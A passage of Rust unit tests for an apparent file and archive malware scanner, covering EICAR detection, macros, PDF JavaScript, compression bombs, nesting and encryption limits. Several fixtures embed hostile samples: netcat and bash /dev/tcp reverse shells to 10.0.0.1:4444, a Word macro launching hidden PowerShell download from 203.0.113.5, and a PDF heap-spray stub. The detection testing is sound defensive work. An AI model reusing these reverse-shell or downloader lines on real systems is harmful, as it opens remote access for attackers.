                walker.zip(Cursor::new(data), "", 1);
                assert_eq!(walker.report.hits.len(), 1, "{:?}", walker.report);
                assert_eq!((walker.report.members, walker.report.unchecked.len()), (2, 0));
            }
        }
    }

    #[test]
    fn a_tar_member_of_an_odd_type_is_read_as_gnu_tar_would() {
        for (kind, found) in [(b'0', 1), (b'7', 1), (b'Z', 1), (b'5', 0), (b'2', 0)] {
            let mut header = tar::Header::new_ustar();
            header.set_entry_type(tar::EntryType::new(kind));
            header.set_size(27);
            let mut builder = tar::Builder::new(Vec::new());
            builder.append_data(&mut header, "a.sh", b"nc -e /bin/sh 10.0.0.1 4444".as_slice()).unwrap();
            let report = inspect_bytes("a.tar", &builder.into_inner().unwrap(), &limits());
            assert_eq!(report.hits.iter().filter(|h| h.member.is_some()).count(), found, "{}", kind as char);
        }
    }

    #[test]
    fn a_file_gone_before_it_is_read_is_not_an_archive_that_cannot_be_read() {
        let dir = tempfile::tempdir().unwrap();
        let report = inspect(&dir.path().join("moved.deb"), &limits());
        assert!(report.gone && report.hits.is_empty() && report.unchecked.is_empty());
        assert!(!inspect_bytes("here.sh", b"#!/bin/sh\n:\n", &limits()).gone);
    }

    fn inspect_bytes(name: &str, bytes: &[u8], limits: &Limits) -> ContentReport {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join(name);
        std::fs::write(&path, bytes).unwrap();
        inspect(&path, limits)
    }

    #[test]
    fn eicar_inside_a_zip_is_found_and_named() {
        let report = inspect_bytes("a.zip", &zip_of(&[("readme.txt", b"hello"), ("eicar.com", &samples::eicar())]), &limits());
        assert_eq!(report.members, 2);
        assert_eq!(report.hits.len(), 1);
        assert_eq!(report.hits[0].rule, "eicar_test_file");
        assert_eq!(report.hits[0].member.as_deref(), Some("eicar.com"));
        assert_eq!(report.hits[0].member_sha256.as_ref().unwrap().len(), 64);
        assert!(report.unchecked.is_empty());
    }

    #[test]
    fn a_macro_in_a_word_document_is_read_and_judged() {
        let source = "Attribute VB_Name = \"ThisDocument\"\r\nSub Document_Open()\r\n  Shell \"powershell -w hidden -c iwr http://203.0.113.5/a\"\r\nEnd Sub\r\n";
        let project = crate::documents::tests::vba_project(source);
        let docm = zip_of(&[("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w:document/>"), ("word/vbaProject.bin", &project)]);
        let report = inspect_bytes("letter.docm", &docm, &limits());
        let rules: Vec<&str> = report.hits.iter().map(|h| h.rule.as_str()).collect();
        assert!(rules.contains(&"macro_starts_a_program"), "{rules:?}");
        let hit = report.hits.iter().find(|h| h.rule == "macro_starts_a_program").unwrap();
        assert_eq!(hit.member.as_deref(), Some("word/vbaProject.bin › macro VBA/ThisDocument"));
        assert_eq!(report.severity(), Some(Severity::Critical));

        // The same project as an old .doc, where the file itself is the OLE.
        let report = inspect_bytes("letter.doc", &project, &limits());
        assert!(report.hits.iter().any(|h| h.rule == "macro_starts_a_program"));
    }

    #[test]
    fn a_pdf_with_its_script_in_a_compressed_stream_is_judged() {
        use std::io::Write;
        let mut z = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
        z.write_all(b"var s = unescape(\"%u9090%u9090%u9090\"); eval(String.fromCharCode(97));").unwrap();
        let packed = z.finish().unwrap();
        let mut pdf = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Open#41ction 2 0 R >>\nendobj\n2 0 obj\n<< /S /J#61vaScript /JS 3 0 R >>\nendobj\n3 0 obj\n<< /Filter /FlateDecode >>\nstream\n".to_vec();
        pdf.extend_from_slice(&packed);
        pdf.extend_from_slice(b"\nendstream\nendobj\n%%EOF\n");
        let report = inspect_bytes("invoice.pdf", &pdf, &limits());
        assert!(report.hits.iter().any(|h| h.rule == "pdf_runs_javascript_on_open"), "{:?}", report.hits);
    }

    #[test]
    fn a_script_inside_a_tar_gz_is_found() {
        let shell = b"#!/bin/sh\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n";
        let archive = gzip_of(&tar_of(&[("pkg/install.sh", shell)]));
        let report = inspect_bytes("pkg.tar.gz", &archive, &limits());
        assert_eq!(report.hits[0].member.as_deref(), Some("pkg/install.sh"));
        assert_eq!(report.severity(), Some(Severity::Critical));
    }

    #[test]
    fn a_plain_gzip_and_a_plain_tar_are_opened_too() {
        let report = inspect_bytes("x.gz", &gzip_of(&samples::eicar()), &limits());
        assert_eq!(report.hits.len(), 1);

        let report = inspect_bytes("x.tar", &tar_of(&[("e.com", &samples::eicar())]), &limits());
        assert_eq!(report.hits.len(), 1);
    }

    #[test]
    fn every_member_of_a_gzip_is_read_and_what_follows_them_is_not() {
        let mut two = gzip_of(b"harmless\n");
        two.extend(gzip_of(b"nc -e /bin/sh 10.0.0.1 4444\n"));
        assert!(!inspect_bytes("two.gz", &two, &limits()).hits.is_empty(), "the second member is read");

        for tail in [&[0u8; 512][..], b"\x1f and no gzip"] {
            let mut padded = gzip_of(&samples::eicar());
            padded.extend_from_slice(tail);
            let report = inspect_bytes("padded.gz", &padded, &limits());
            assert!(!report.hits.is_empty() && report.unchecked.is_empty(), "{:?}", report.unchecked);
        }
    }

    #[test]
    fn a_script_inside_a_tar_xz_and_a_plain_xz_is_found() {
        let packed = xz_of(&tar_of(&[("notes.txt", b"hello"), ("e.com", &samples::eicar())]));
        let report = inspect_bytes("x.tar.xz", &packed, &limits());
        assert_eq!(report.members, 2);
        assert_eq!(report.hits.len(), 1);
        assert_eq!(report.hits[0].member.as_deref(), Some("e.com"));

        let report = inspect_bytes("x.xz", &xz_of(&samples::eicar()), &limits());
        assert_eq!(report.hits.len(), 1);

        // Two streams in one file, which xz reads as one: half the sample in each.
        let sample = samples::eicar();
        let (first, second) = sample.split_at(20);
        let mut two = xz_of(first);
        two.extend(xz_of(second));
        assert_eq!(inspect_data(&two, &limits()).hits.len(), 1);
    }

    #[test]
    fn an_xz_bomb_and_a_cut_xz_are_reported() {
        let bomb = xz_of(&vec![0u8; 8 * MB as usize]);
        let report = inspect_bytes("bomb.xz", &bomb, &limits());
        assert!(report.unchecked.iter().any(|u| matches!(u, Unchecked::Bomb { .. })), "{:?}", report.unchecked);

        let mut cut = xz_of(&noise(100_000));
        cut.truncate(50_000);
        let report = inspect_bytes("cut.xz", &cut, &limits());
        assert!(report.unchecked.iter().any(|u| matches!(u, Unchecked::Unreadable { .. })), "{:?}", report.unchecked);
    }

    #[test]
    fn an_xz_that_asks_for_too_much_memory_is_refused_before_it_gets_it() {
        // The dictionary size of the first block, 1.5 GB, with the block header's checksum made again.
        let mut packed = xz_of(b"small");
        let header = 12..12 + (packed[12] as usize + 1) * 4;
        let flag = packed[header.clone()].windows(2).position(|w| w == [0x21, 0x01]).unwrap();
        packed[header.start + flag + 2] = 37;
        let mut crc = flate2::Crc::new();
        crc.update(&packed[header.start..header.end - 4]);
        packed[header.end - 4..header.end].copy_from_slice(&crc.sum().to_le_bytes());
        let report = inspect_bytes("big.xz", &packed, &limits());
        assert!(matches!(&report.unchecked[..], [Unchecked::Unreadable { reason, .. }] if reason.contains("memory")), "{:?}", report.unchecked);
    }

    #[test]
    fn an_archive_with_no_reader_is_named_and_not_passed_over() {
        let kinds: [(&str, &[u8]); 3] = [("RAR", b"Rar!\x1A\x07\x01\0"), ("bzip2", b"BZh91AY&SY"), ("Zstandard", b"\x28\xB5\x2F\xFD")];
        for (format, head) in kinds {
            let mut bytes = head.to_vec();
            bytes.extend(noise(300));
            for report in [inspect_bytes("a", &bytes, &limits()), inspect_bytes("a.zip", &zip_of(&[("in", &bytes)]), &limits())] {
                assert_eq!(report.severity(), Some(Severity::Info));
                assert!(matches!(&report.unchecked[..], [Unchecked::Unsupported { format: named, .. }] if named == format));
                assert!(report.unchecked[0].sentence().contains("was not checked"));
            }
        }
        assert!(from_distribution(Path::new("/usr/lib/modules/7.0/kernel/fs/x.ko.zst")));
        assert!(!from_distribution(Path::new("/usr/local/lib/x.zst")) && !from_distribution(Path::new("/home/u/lib/x.zst")));
        // The letters alone are text.
        assert!(inspect_bytes("a.txt", b"BZh9 is how a bzip2 file starts", &limits()).unchecked.is_empty());
    }

    #[test]
    fn a_zip_inside_a_zip_inside_a_gzip_is_followed() {
        let inner = zip_of(&[("eicar.com", &samples::eicar())]);
        let outer = zip_of(&[("inner.zip", &inner)]);
        let report = inspect_bytes("outer.zip.gz", &gzip_of(&outer), &limits());
        assert_eq!(
            report.hits[0].member.as_deref(),
            Some("(gzip contents) › inner.zip › eicar.com")
        );
    }

    #[test]
    fn nesting_stops_at_the_depth_limit_and_says_so() {
        let mut nested = zip_of(&[("eicar.com", &samples::eicar())]);
        for level in 0..4 {
            nested = zip_of(&[(&format!("level{level}.zip"), &nested)]);
        }
        let report = inspect_bytes("deep.zip", &nested, &limits());
        assert!(report.hits.is_empty(), "the payload is below the depth limit");
        assert!(report.unchecked.iter().any(|u| matches!(u, Unchecked::TooDeep { .. })));
        assert_eq!(report.severity(), Some(Severity::Info));
    }

    #[test]
    fn a_zip_bomb_is_stopped_early_and_reported() {
        // 64 MB of zeros, which deflates to about 64 KB.
        let zeros = vec![0u8; 64 * MB as usize];
        let bomb = zip_of(&[("zeros.bin", &zeros)]);
        drop(zeros);
        assert!(bomb.len() < 2 * MB as usize);

        let started = std::time::Instant::now();
        let report = inspect_bytes("bomb.zip", &bomb, &limits());
        assert!(started.elapsed() < std::time::Duration::from_secs(30));

        assert!(report.unchecked.iter().any(|u| matches!(u, Unchecked::Bomb { .. })), "{:?}", report.unchecked);
        assert_eq!(report.severity(), Some(Severity::Warning));
    }

    #[test]
    fn a_bomb_bigger_than_the_member_limit_is_still_called_a_bomb() {
        // Compressed to about 200 KB, so the ratio ceiling is above the 32 MB
        // member limit, and only the ratio says what this is.
        let zeros = vec![0u8; 200 * MB as usize];
        let zipped = zip_of(&[("zeros.bin", &zeros)]);
        let gzipped = gzip_of(&zeros);
        drop(zeros);

        for (name, bytes) in [("big.zip", zipped), ("big.gz", gzipped)] {
            let report = inspect_bytes(name, &bytes, &limits());
            assert!(
                report.unchecked.iter().any(|u| matches!(u, Unchecked::Bomb { .. })),
                "{name}: {:?}",
                report.unchecked
            );
        }
    }

    #[test]
    fn a_large_honest_gzip_is_partly_checked_and_not_a_bomb() {
        let report = inspect_bytes("data.gz", &gzip_of(&noise(40 * MB)), &limits());
        assert!(report.unchecked.iter().any(|u| matches!(u, Unchecked::MemberTooLarge { .. })), "{:?}", report.unchecked);
        assert!(!report.unchecked.iter().any(|u| matches!(u, Unchecked::Bomb { .. })));
    }

    #[test]
    fn a_gzip_bomb_is_stopped_by_the_stream_ceiling() {
        let zeros = vec![0u8; 64 * MB as usize];
        let bomb = gzip_of(&zeros);
        drop(zeros);
        let report = inspect_bytes("bomb.gz", &bomb, &limits());
        assert!(report.unchecked.iter().any(|u| matches!(u, Unchecked::Bomb { .. })), "{:?}", report.unchecked);
    }

    #[test]
    fn a_tar_gz_bomb_is_stopped_by_the_stream_ceiling() {
        let zeros = vec![0u8; 64 * MB as usize];
        let bomb = gzip_of(&tar_of(&[("zeros.bin", &zeros)]));
        drop(zeros);
        let report = inspect_bytes("bomb.tar.gz", &bomb, &limits());
        assert!(report.unchecked.iter().any(|u| matches!(u, Unchecked::Bomb { .. })), "{:?}", report.unchecked);
    }

    #[test]
    fn honest_compression_is_not_a_bomb() {
        // Text compresses well, but nowhere near two hundred to one.
        let text: Vec<u8> = (0..200_000).flat_map(|i| format!("line {i} of an ordinary log\n").into_bytes()).collect();
        let report = inspect_bytes("logs.zip", &zip_of(&[("app.log", &text)]), &limits());
        assert!(report.unchecked.is_empty(), "{:?}", report.unchecked);
    }

    #[test]
    fn the_member_count_limit_stops_the_walk() {
        let members: Vec<(String, Vec<u8>)> = (0..6).map(|i| (format!("f{i}.txt"), b"x".to_vec())).collect();
        let refs: Vec<(&str, &[u8])> = members.iter().map(|(n, d)| (n.as_str(), d.as_slice())).collect();
        let small = Limits { members: 3, ..limits() };
        let report = inspect_bytes("many.zip", &zip_of(&refs), &small);
        assert_eq!(report.members, 3);
        assert!(report.unchecked.contains(&Unchecked::TooManyMembers { limit: 3 }));
    }

    #[test]
    fn the_total_limit_stops_the_walk() {
        let block = noise(3 * MB);
        let tight = Limits { total_bytes: 4 * MB, ..limits() };
        let report = inspect_bytes("big.zip", &zip_of(&[("a.bin", &block), ("b.bin", &block), ("c.bin", &block)]), &tight);
        assert!(report.unchecked.contains(&Unchecked::TooLarge { limit_mb: 4 }));
        assert!(report.members < 3);
    }

    #[test]
    fn a_large_member_is_checked_as_far_as_the_limit() {
        let big = noise(3 * MB);
        let small = Limits { member_bytes: MB, ..limits() };
        let report = inspect_bytes("big.zip", &zip_of(&[("big.bin", &big)]), &small);
        assert!(report.unchecked.iter().any(|u| matches!(u, Unchecked::MemberTooLarge { .. })));
    }

    #[test]
    fn an_encrypted_member_is_reported_rather_than_passed_over() {
        let mut archive = zip_of(&[("secret.exe", b"MZ whatever")]);
        // Sets the encryption flag in the local and the central header.
        for signature in [&b"PK\x03\x04"[..], &b"PK\x01\x02"[..]] {
            let at = archive.windows(4).position(|w| w == signature).unwrap();
            let flag = if signature[2] == 3 { at + 6 } else { at + 8 };
            archive[flag] |= 1;
        }
        let report = inspect_bytes("locked.zip", &archive, &limits());
        assert!(report.unchecked.contains(&Unchecked::Encrypted { member: "secret.exe".into() }), "{:?}", report.unchecked);
    }

    #[test]
    fn a_broken_archive_is_reported_as_unreadable() {
        let mut broken = b"PK\x03\x04".to_vec();
        broken.extend_from_slice(&[0xAB; 100]);
        let report = inspect_bytes("broken.zip", &broken, &limits());
        assert!(report.unchecked.iter().any(|u| matches!(u, Unchecked::Unreadable { .. })));
    }

    #[test]
    fn eicar_inside_a_7z_is_found() {
        let mut out = Cursor::new(Vec::new());
        {
            let mut writer = sevenz_rust2::ArchiveWriter::new(&mut out).unwrap();
            let eicar = samples::eicar();
            writer
                .push_archive_entry(sevenz_rust2::ArchiveEntry::new_file("eicar.com"), Some(eicar.as_slice()))
                .unwrap();
            writer.finish().unwrap();
        }
        let report = inspect_bytes("a.7z", &out.into_inner(), &limits());
        assert_eq!(report.hits.len(), 1, "{:?}", report);
        assert_eq!(report.hits[0].member.as_deref(), Some("eicar.com"));
    }

    #[test]
    fn a_file_named_like_an_archive_is_judged_by_its_bytes() {
        let report = inspect_bytes("notes.zip", b"just some text", &limits());
        assert_eq!(report, ContentReport::default());
    }

    /// Run by scripts/check-false-positives.sh, not by `cargo test`.
    ///
    /// Every file under the system directories of a clean machine goes
    /// through the rules and the archive reader, and anything above
    /// information counts against the budget.
    #[test]
    #[ignore]
    fn false_positive_budget() {
        const BUDGET: usize = 0;
        let roots: Vec<String> = std::env::var("GRT_FP_ROOTS")
            .map(|v| v.split(':').map(String::from).collect())
            .unwrap_or_else(|_| vec!["/usr".into(), "/etc".into(), "/opt".into()]);

        let limits = limits();
        let started = std::time::Instant::now();
        let (mut files, mut bytes, mut members) = (0u64, 0u64, 0u64);
        let mut alarms: Vec<String> = Vec::new();
        let mut info: std::collections::BTreeMap<String, usize> = Default::default();

        for root in &roots {
            for entry in walkdir::WalkDir::new(root).follow_links(false).into_iter().flatten() {
                if !entry.file_type().is_file() {
                    continue;
                }
                let Ok(metadata) = entry.metadata() else { continue };
                if metadata.len() == 0 || metadata.len() > limits.member_bytes {
                    continue;
                }
                let report = inspect(entry.path(), &limits);
                files += 1;
                bytes += metadata.len();
                members += report.members as u64;

                for hit in &report.hits {
                    if hit.severity == Severity::Info {
                        *info.entry(hit.rule.clone()).or_default() += 1;
                    } else {
                        alarms.push(format!("{} {}{}", hit.rule, entry.path().display(), hit.member.as_ref().map(|m| format!(" › {m}")).unwrap_or_default()));
                    }
                }
                for unchecked in &report.unchecked {
                    if unchecked.severity() != Severity::Info {
                        alarms.push(format!("{} {:?}", entry.path().display(), unchecked));
                    }
                }
            }
        }

        let elapsed = started.elapsed();
        println!("roots: {}", roots.join(" "));
        println!("files: {files}, {} MB, {members} archive members", bytes / MB);
        println!("time: {:.1} s, {:.0} MB/s", elapsed.as_secs_f64(), bytes as f64 / MB as f64 / elapsed.as_secs_f64());
        println!("information only: {info:?}");
        println!("alarms: {} (budget {BUDGET})", alarms.len());
        for alarm in &alarms {
            println!("  {alarm}");
        }
        // The budget is zero today, which makes the comparison look absurd.
        #[allow(clippy::absurd_extreme_comparisons)]
        let within = alarms.len() <= BUDGET;
        assert!(within, "{} alarms on a clean machine, over the budget of {BUDGET}", alarms.len());
    }

    #[test]
    fn the_users_rules_and_indicators_reach_inside_archives() {
        let mut compiler = yara_x::Compiler::new();
        compiler.add_source("rule company_secret { strings: $a = \"PROJECT-NIGHTJAR\" condition: $a }").unwrap();
        let payload = b"internal: PROJECT-NIGHTJAR plans".to_vec();
        let dropper = b"just a binary".to_vec();
        let dropper_hash = format!("{:x}", Sha256::digest(&dropper));

        let with_own = Limits {
            own_rules: Some(Arc::new(compiler.build())),
            indicators: Arc::new(Indicators::parse(&format!("{dropper_hash} known dropper\n"))),
            ..limits()
        };
        let report = inspect_bytes("leak.zip", &zip_of(&[("notes.txt", &payload), ("tool.bin", &dropper)]), &with_own);
        let rules: Vec<&str> = report.hits.iter().map(|h| h.rule.as_str()).collect();
        assert!(rules.contains(&"own:company_secret"), "{rules:?}");
        assert!(rules.contains(&"indicator"));
        let indicator = report.hits.iter().find(|h| h.rule == "indicator").unwrap();
        assert_eq!(indicator.member.as_deref(), Some("tool.bin"));
        assert_eq!(indicator.severity, Severity::Critical);
    }

    #[test]
    fn the_report_survives_being_stored_and_read_back() {
        let report = ContentReport {
            hits: vec![],
            members: 2,
            unchecked: vec![Unchecked::Bomb { member: "x".into(), ratio: 200 }],
            gone: false,
        };
        let text = serde_json::to_string(&report).unwrap();
        assert_eq!(serde_json::from_str::<ContentReport>(&text).unwrap(), report);
    }
}
